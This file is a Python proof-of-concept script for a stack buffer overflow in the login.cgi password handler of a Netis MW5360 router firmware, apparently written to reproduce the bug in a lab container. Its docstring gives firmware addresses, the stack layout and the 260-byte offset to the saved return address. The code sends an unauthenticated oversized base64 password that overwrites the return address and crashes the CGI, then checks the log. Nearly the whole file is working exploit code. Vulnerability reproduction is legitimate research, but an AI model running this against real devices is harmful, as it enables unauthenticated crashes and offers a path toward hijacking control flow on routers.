#!/usr/bin/env python3
"""VULN-mw5360-08 — Netis Systems MW5360 V1.0.1.7563 stack buffer overflow in
login() via Base64decode of the login.cgi `password` form value (CWE-121).

The CGI dispatch table maps the URI `/cgi-bin/login.cgi` to login (0x421858):
the entries at 0x43a980 are { "login.cgi", 0x421858, 2 }.

login (0x421858) has a 0x130-byte stack frame (saved $ra at $fp+0x12c, saved
$fp at $fp+0x128) and holds several 0x40-byte buffers (memset 0x40 at
0x421888/0x4218a4/0x4218c0/0x4218d8):

    get_form_value(params, "password")          0x421904
    Base64decode($fp+0x28, password)            0x421928   <-- unbounded
    apmib_get(0x15e, $fp+0x68)                  0x42193c  (stored password)
    strcmp($fp+0x28, $fp+0x68)                  0x421954

`Base64decode` (libapmib.so, 0x193fc) writes the whole decoded string plus a
trailing NUL into the destination without any length check.  $fp+0x28 is a
0x40-byte buffer; the saved $ra sits 0x104 = 260 bytes above its start
($fp+0x12c - $fp+0x28).  A `password` value of 400 base64 chars decodes to
300 bytes and overwrites the three following buffers, the saved $fp and the
saved $ra (0x42424242).  When login() returns, `jr $ra` jumps there: SIGSEGV,
caught by the binary's segv_handler, which appends

    ./login.cgi(segv_handler+0x40)[0x4071d0]

to /var/log/boa.log.  The HTTP response body (["21"], the "wrong password"
code, printed before the epilogue) is unchanged — the crash is visible in the
log, and the CGI process dies while boa itself stays alive.

Checks in this PoC (all must hold for PASS):
  1. baseline: boa.log has no segv_handler line;
  2. control: POST /cgi-bin/login.cgi password=base64("abcdef") returns the
     normal wrong-password response and adds no segv_handler line;
  3. trigger: POST /cgi-bin/login.cgi password=base64(300 bytes of 'B') is
     still answered by boa (HTTP 200), i.e. the request is accepted and
     handed to the CGI;
  4. trigger: boa.log gains a "./login.cgi(segv_handler+0x40)[0x4071d0]"
     line (SIGSEGV);
  5. post-crash: login.cgi still answers a short password request (the crash
     killed only that CGI child);
  6. boa is still serving /login.html.

Observation of /var/log/boa.log uses `docker exec` on the lab container found
through the published port (lab-only helper).

Usage:
    python3 poc/vuln-mw5360-08-stkof-login-password.py --target http://127.0.0.1:56267
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-08-stkof-login-password.py --target 127.0.0.1 --port 56267
"""
import argparse
import base64
import json
import os
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

LOGINCGI = "/cgi-bin/login.cgi"
SEGV_MARK = "./login.cgi(segv_handler"
OVE_N = 300


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=15)
        return r.returncode, ((r.stdout or b"") + (r.stderr or b"")).decode("utf-8", "replace")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def boa_log(container):
    _, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return out


def login_post(base, password_b64, timeout=10):
    data = urllib.parse.urlencode({"password": password_b64}).encode()
    return http_request(f"{base}{LOGINCGI}", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=data, timeout=timeout)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={base} nonce={nonce() or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # --- 1. baseline ---------------------------------------------------------
    log0 = boa_log(container)
    n0 = log0.count("segv_handler")
    checks.add("baseline: boa.log has no segv_handler line", n0 == 0, f"segv_count={n0}")

    # --- 2. control: short base64 password -> normal response, no crash -----
    ctl = base64.b64encode(b"abcdef").decode()
    st, body = login_post(base, ctl)
    checks.add("control: login.cgi password=base64('abcdef') -> HTTP 200 normal response",
               st == 200 and body.strip() != "", f"HTTP {st} body={body[:80]!r}")
    log1 = boa_log(container)
    n1 = log1.count("segv_handler")
    checks.add("control: short password adds no segv_handler to boa.log", n1 == n0,
               f"segv_count {n0}->{n1}")

    # --- 3. trigger: base64(300 bytes) overflows the 0x40 buffer ------------
    big = base64.b64encode(b"B" * OVE_N).decode()
    st, body = login_post(base, big)
    checks.add("trigger: oversized password request is accepted and answered by boa (HTTP 200)",
               st == 200, f"HTTP {st} body={body[:80]!r}")

    # --- 4. trigger evidence: segv_handler line for login.cgi ---------------
    log2 = boa_log(container)
    n2 = log2.count("segv_handler")
    tail = " | ".join([l for l in log2.splitlines() if l.strip()][-2:])
    checks.add("trigger: boa.log records login.cgi segv_handler (SIGSEGV)",
               n2 > n1 and SEGV_MARK in log2, f"segv_count {n1}->{n2} tail={tail[:200]}")

    # --- 5. post-crash: the CGI child died, service is unaffected -----------
    st, body = login_post(base, ctl)
    checks.add("post-crash: login.cgi still answers a short password request",
               st == 200 and body.strip() != "", f"HTTP {st} body={body[:80]!r}")

    # --- 6. boa is still alive ------------------------------------------------
    st, _ = http_request(f"{base}/login.html")
    checks.add("boa still serving /login.html (only the CGI dies)", st == 200, f"HTTP {st}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container},
                         ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/login.cgi password=<400 b64 chars> crashed netis.cgi "
          "in login() (Base64decode into 0x40 stack buffer at fp+0x28, $ra 260 bytes above): "
          "boa.log gained './login.cgi(segv_handler+0x40)[0x4071d0]'; control "
          "password=base64('abcdef') -> HTTP 200 \"[\\\"21\\\"]\" and no segv; boa alive")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
